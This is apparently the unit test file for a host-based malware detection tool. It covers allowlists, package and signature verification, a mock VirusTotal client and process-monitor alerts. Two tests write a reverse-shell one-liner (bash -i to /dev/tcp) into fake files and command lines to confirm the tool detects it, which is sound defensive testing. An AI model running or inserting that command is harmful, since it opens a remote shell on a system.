import hashlib
import http.server
import json
import os
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from defendra import config, reputation as R
from defendra.alerts import Alert
from defendra.malware_scanner import MalwareScanner


class FakeAlerts:
    def __init__(self):
        self.emitted = []

    def emit(self, a):
        self.emitted.append(a)


class FakeResponse:
    def on_malicious_process(self, *a, **k):
        pass

    def quarantine_allowed(self, p):
        return False


def packed_elf(path):
    """An ELF-looking file of random bytes: trips only the weak entropy heuristic."""
    path.write_bytes(b"\x7fELF" + os.urandom(20000))
    return path


class AllowlistTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.t = Path(self.tmp.name)
        self.al = self.t / "allow.txt"

    def tearDown(self):
        self.tmp.cleanup()

    def test_add_and_load(self):
        f = self.t / "tool.bin"
        f.write_bytes(b"hello")
        d = R.add_to_allowlist(f, "my tool", path=self.al)
        self.assertEqual(d, hashlib.sha256(b"hello").hexdigest())
        self.assertIn(d, R.load_allowlist(self.al))
        self.assertEqual(R.load_allowlist(self.al)[d], "my tool")

    def test_ignores_junk_lines(self):
        self.al.write_text("# comment\nnot-a-hash\n" + "a" * 64 + "  # ok\n" + "g" * 64 + "\n")
        self.assertEqual(list(R.load_allowlist(self.al)), ["a" * 64])

    def test_known_good_only_for_exact_content(self):
        f = self.t / "x.bin"
        f.write_bytes(b"one")
        R.add_to_allowlist(f, path=self.al)
        rep = R.Reputation({}, allowlist_path=self.al)
        self.assertEqual(rep.known_good(f), "allowlisted")
        f.write_bytes(b"two!")                                  # content changed: no longer trusted
        self.assertIsNone(rep.known_good(f))

    def test_missing_file_not_trusted(self):
        self.assertIsNone(R.Reputation({}, allowlist_path=self.al).known_good(self.t / "nope"))


class DpkgTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.t = Path(self.tmp.name)
        self.info = self.t / "info"
        self.info.mkdir()
        self.f = self.t / "bin" / "tool"
        self.f.parent.mkdir()
        self.f.write_bytes(b"genuine")
        rel = os.path.realpath(self.f).lstrip("/")             # the code compares resolved paths (Windows 8.3 names like RUNNER~1 expand)
        md5 = hashlib.md5(b"genuine").hexdigest()
        (self.info / "pkg.md5sums").write_text(f"{md5}  {rel}\n")

    def tearDown(self):
        self.tmp.cleanup()

    def check(self):
        with mock.patch.object(R, "DPKG_INFO", self.info), \
                mock.patch.object(R, "_dpkg_query", lambda p: "pkg" if p == os.path.realpath(self.f) else None):
            return R.dpkg_verified(str(self.f))

    def test_unmodified_package_file_verified(self):
        self.assertEqual(self.check(), "pkg")

    def test_modified_package_file_rejected(self):
        self.f.write_bytes(b"trojaned")
        self.assertIsNone(self.check())

    def test_unowned_file_rejected(self):
        with mock.patch.object(R, "DPKG_INFO", self.info), mock.patch.object(R, "_dpkg_query", lambda p: None):
            self.assertIsNone(R.dpkg_verified(str(self.f)))

    def test_file_missing_from_md5sums_rejected(self):
        (self.info / "pkg.md5sums").write_text("")
        self.assertIsNone(self.check())

    def test_query_parsing_ignores_diversions_and_multi_package(self):
        out = "diversion by x from: /a\nfoo, bar: /usr/bin/z\nbaz:amd64: /usr/bin/q\n"
        with mock.patch("defendra.integrations.run", return_value=(0, out, "")):
            self.assertEqual(R._dpkg_query("/usr/bin/q"), "baz:amd64")
        with mock.patch("defendra.integrations.run", return_value=(0, "foo, bar: /usr/bin/z\n", "")):
            self.assertIsNone(R._dpkg_query("/usr/bin/z"))

    def test_real_dpkg_if_available(self):
        if not os.path.exists("/usr/bin/dpkg-query") or not os.path.exists("/bin/sh"):
            self.skipTest("no dpkg")
        pkg = R.dpkg_verified("/usr/bin/dpkg-query")
        self.assertTrue(pkg is None or isinstance(pkg, str))


class AuthenticodeTests(unittest.TestCase):
    TRUSTED = ["Microsoft Corporation"]

    def test_valid_trusted(self):
        t = json.dumps({"Status": "Valid", "Subject": "CN=Microsoft Corporation, O=Microsoft Corporation, L=Redmond"})
        self.assertEqual(R.parse_authenticode(t, self.TRUSTED), "Microsoft Corporation")

    def test_quoted_cn(self):
        t = json.dumps({"Status": "Valid", "Subject": 'CN="Microsoft Corporation", O=X'})
        self.assertEqual(R.parse_authenticode(t, self.TRUSTED), "Microsoft Corporation")

    def test_untrusted_publisher_rejected(self):
        t = json.dumps({"Status": "Valid", "Subject": "CN=Evil Corp"})
        self.assertIsNone(R.parse_authenticode(t, self.TRUSTED))

    def test_invalid_status_rejected(self):
        for st in ("HashMismatch", "NotSigned", "UnknownError", "NotTrusted"):
            t = json.dumps({"Status": st, "Subject": "CN=Microsoft Corporation"})
            self.assertIsNone(R.parse_authenticode(t, self.TRUSTED), st)

    def test_lookalike_name_rejected(self):
        t = json.dumps({"Status": "Valid", "Subject": "CN=Microsoft Corporation Ltd"})
        self.assertIsNone(R.parse_authenticode(t, self.TRUSTED))

    def test_garbage(self):
        for t in ("", "oops", "[]", "null", json.dumps({"Status": "Valid"})):
            self.assertIsNone(R.parse_authenticode(t, self.TRUSTED))


class SuppressionTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.t = Path(self.tmp.name)
        self.al = self.t / "allow.txt"
        self.alerts = FakeAlerts()
        self.scanner = MalwareScanner(config.load(), self.alerts, FakeResponse())
        self.scanner.cfg = dict(self.scanner.cfg, entropy_threshold=7.0)

    def tearDown(self):
        self.tmp.cleanup()

    def names(self, p):
        return [f.name for f in self.scanner.scan_file(p)]

    def test_packed_exe_flagged_without_reputation(self):
        f = packed_elf(self.t / "app")
        self.assertIn("High-entropy (packed/encrypted) executable", self.names(f))

    def test_allowlisted_packed_exe_quiet(self):
        f = packed_elf(self.t / "app")
        R.add_to_allowlist(f, path=self.al)
        self.scanner.reputation = R.Reputation({}, allowlist_path=self.al)
        self.assertEqual(self.names(f), [])
        self.assertEqual(self.scanner.reputation.suppressed, 1)

    def test_strong_finding_never_suppressed(self):
        f = self.t / "app"
        f.write_bytes(b"\x7fELF" + os.urandom(20000) + b"\nbash -i >& /dev/tcp/1.2.3.4/9\n")
        R.add_to_allowlist(f, path=self.al)
        self.scanner.reputation = R.Reputation({}, allowlist_path=self.al)
        names = self.names(f)
        self.assertIn("Reverse shell one-liner", names)
        self.assertIn("High-entropy (packed/encrypted) executable", names)     # nothing is dropped when anything strong is present

    def test_hash_blocklist_beats_allowlist(self):
        f = packed_elf(self.t / "app")
        R.add_to_allowlist(f, path=self.al)
        self.scanner.reputation = R.Reputation({}, allowlist_path=self.al)
        self.scanner.bad_hashes = {R.sha256_of(f)}
        names = self.names(f)
        self.assertIn("Known malicious hash", names)
        self.assertIn("High-entropy (packed/encrypted) executable", names)

    def test_other_files_unaffected(self):
        a = packed_elf(self.t / "a")
        b = packed_elf(self.t / "b")
        R.add_to_allowlist(a, path=self.al)
        self.scanner.reputation = R.Reputation({}, allowlist_path=self.al)
        self.assertEqual(self.names(a), [])
        self.assertTrue(self.names(b))


class FakeVT(http.server.BaseHTTPRequestHandler):
    answers = {}
    seen = []

    def log_message(self, *a):
        pass

    def do_GET(self):
        FakeVT.seen.append((self.path, self.headers.get("x-apikey")))
        digest = self.path.rsplit("/", 1)[-1]
        a = FakeVT.answers.get(digest)
        if a is None:
            self.send_response(404)
            self.end_headers()
        elif isinstance(a, int):
            self.send_response(a)
            self.end_headers()
        else:
            body = json.dumps({"data": {"attributes": {"last_analysis_stats": a}}}).encode()
            self.send_response(200)
            self.end_headers()
            self.wfile.write(body)


class VirusTotalTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = http.server.HTTPServer(("127.0.0.1", 0), FakeVT)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.url = f"http://127.0.0.1:{cls.srv.server_address[1]}/api/v3"

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def setUp(self):
        FakeVT.answers, FakeVT.seen = {}, []
        self.tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.t = Path(self.tmp.name)
        self.alerts = FakeAlerts()
        self.f = self.t / "sample.bin"
        self.f.write_bytes(b"sample-content")
        self.digest = R.sha256_of(self.f)

    def tearDown(self):
        self.tmp.cleanup()

    def vt(self, **over):
        s = {"enabled": True, "api_key": "KEY123", "base_url": self.url, "allow_insecure_http": True, "min_engines": 5}
        s.update(over)
        return R.VirusTotal({"reputation": {"virustotal": s}}, self.alerts, cache_path=self.t / "c.json")

    def flagged(self, sev="HIGH"):
        return Alert(sev, "MALWARE", "Something", "d", path=str(self.f))

    def test_disabled_by_default(self):
        vt = R.VirusTotal({}, self.alerts, cache_path=self.t / "c.json")
        self.assertFalse(vt.active)
        vt.handle(self.flagged())
        self.assertTrue(vt.q.empty())

    def test_enabled_without_key_is_limited(self):
        with mock.patch.dict(os.environ, {}, clear=False):
            os.environ.pop("DEFENDRA_VT_KEY", None)
            vt = self.vt(api_key="")
        self.assertFalse(vt.active)
        self.assertIn("API key", vt.limited)

    def test_https_required_except_localhost_test_mode(self):
        self.assertFalse(self.vt(base_url="http://example.com/api", allow_insecure_http=True).active)
        self.assertFalse(self.vt(allow_insecure_http=False).active)
        self.assertTrue(self.vt().active)
        self.assertTrue(self.vt(base_url="https://www.virustotal.com/api/v3", allow_insecure_http=False).active)

    def test_only_hash_is_sent_never_the_file(self):
        FakeVT.answers[self.digest] = {"malicious": 30, "suspicious": 0, "harmless": 5}
        vt = self.vt()
        vt.process_one(str(self.f), self.digest)
        self.assertEqual(FakeVT.seen, [(f"/api/v3/files/{self.digest}", "KEY123")])

    def test_many_engines_raise_alert(self):
        FakeVT.answers[self.digest] = {"malicious": 30, "suspicious": 2, "harmless": 5}
        vt = self.vt()
        vt.process_one(str(self.f), self.digest)
        a = self.alerts.emitted[-1]
        self.assertEqual((a.severity, a.source), ("CRITICAL", "REPUTATION"))
        self.assertIn("32 of 37", a.title)
        self.assertNotIn("KEY123", a.title + a.detail)

    def test_few_engines_no_alert(self):
        FakeVT.answers[self.digest] = {"malicious": 2, "harmless": 60}
        vt = self.vt()
        vt.process_one(str(self.f), self.digest)
        self.assertEqual(self.alerts.emitted, [])

    def test_unknown_file_no_alert_and_cached(self):
        vt = self.vt()
        vt.process_one(str(self.f), self.digest)
        self.assertEqual(self.alerts.emitted, [])
        vt.handle(self.flagged())                               # second time: served from cache, no new request
        self.assertEqual(len(FakeVT.seen), 1)
        self.assertTrue(vt.q.empty())

    def test_cached_verdict_still_alerts(self):
        FakeVT.answers[self.digest] = {"malicious": 9, "harmless": 1}
        vt = self.vt()
        vt.process_one(str(self.f), self.digest)
        n = len(self.alerts.emitted)
        vt.handle(self.flagged())
        self.assertEqual(len(self.alerts.emitted), n + 1)
        self.assertEqual(len(FakeVT.seen), 1)

    def test_bad_key_disables_and_reports(self):
        FakeVT.answers[self.digest] = 401
        vt = self.vt()
        vt.process_one(str(self.f), self.digest)
        self.assertFalse(vt.active)
        self.assertIn("rejected", vt.limited)
        self.assertNotIn("KEY123", vt.limited)

    def test_server_down_reports_without_secrets(self):
        vt = self.vt(base_url="http://127.0.0.1:1/api/v3")
        vt.process_one(str(self.f), self.digest)
        self.assertIn("unreachable", vt.limited)
        self.assertNotIn("KEY123", vt.limited)
        self.assertNotIn("127.0.0.1", vt.limited)

    def test_redirect_not_followed(self):
        FakeVT.answers[self.digest] = 302
        vt = self.vt()
        vt.process_one(str(self.f), self.digest)
        self.assertIn("HTTP 302", vt.limited)

    def test_only_flagged_files_looked_up(self):
        vt = self.vt()
        vt.handle(Alert("LOW", "MALWARE", "x", "d", path=str(self.f)))
        vt.handle(Alert("HIGH", "REPUTATION", "x", "d", path=str(self.f)))     # our own follow-ups never loop
        vt.handle(Alert("HIGH", "AUTH", "x", "d"))                              # no file
        vt.handle(Alert("HIGH", "MALWARE", "x", "d", path=str(self.t / "gone")))
        self.assertTrue(vt.q.empty())
        vt.handle(self.flagged("MEDIUM"))
        self.assertFalse(vt.q.empty())

    def test_large_files_skipped(self):
        vt = self.vt(max_file_mb=0)
        vt.handle(self.flagged())
        self.assertTrue(vt.q.empty())

    def test_duplicate_pending_not_requeued(self):
        vt = self.vt()
        vt.handle(self.flagged())
        vt.handle(self.flagged())
        self.assertEqual(vt.q.qsize(), 1)

    def test_malformed_response_is_safe(self):
        self.assertIsNone(R.parse_vt({"data": {}}))
        self.assertIsNone(R.parse_vt(None))
        self.assertIsNone(R.parse_vt({"data": {"attributes": {"last_analysis_stats": {"malicious": "x"}}}}))

    def test_worker_thread_end_to_end(self):
        FakeVT.answers[self.digest] = {"malicious": 12, "harmless": 3}
        vt = self.vt()
        vt.MIN_INTERVAL = 0
        threading.Thread(target=vt.run, daemon=True).start()
        vt.handle(self.flagged())
        for _ in range(50):
            if self.alerts.emitted:
                break
            time.sleep(0.1)
        vt.stop()
        self.assertEqual(self.alerts.emitted[-1].source, "REPUTATION")


if __name__ == "__main__":
    unittest.main()


class ProcessMonitorReputationTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.t = Path(self.tmp.name)
        self.exe = self.t / "tmp_tool"
        self.exe.write_bytes(b"ok")

    def tearDown(self):
        self.tmp.cleanup()

    def run_inspect(self, rep, cmdline=()):
        from defendra.process_monitor import ProcessMonitor
        fa = FakeAlerts()
        m = ProcessMonitor({"suspicious_exec_dirs": [str(self.t).lower()], "cpu_miner_threshold": 85, "cpu_miner_seconds": 60}, fa, None)
        m.reputation = rep
        m.inspect({"pid": 999999, "name": "tmp_tool", "exe": str(self.exe), "cmdline": list(cmdline), "username": "bob"})
        return [a.title for a in fa.emitted]

    def test_flagged_without_reputation(self):
        self.assertIn("Process running from temp/download location", self.run_inspect(None))

    def test_allowlisted_exe_not_flagged(self):
        al = self.t / "allow.txt"
        R.add_to_allowlist(self.exe, path=al)
        self.assertNotIn("Process running from temp/download location", self.run_inspect(R.Reputation({}, allowlist_path=al)))

    def test_allowlist_never_hides_command_line_rules(self):
        al = self.t / "allow.txt"
        R.add_to_allowlist(self.exe, path=al)
        titles = self.run_inspect(R.Reputation({}, allowlist_path=al), ["tmp_tool", "bash -i >& /dev/tcp/1.2.3.4/9"])
        self.assertTrue(any("shell" in t.lower() for t in titles), titles)
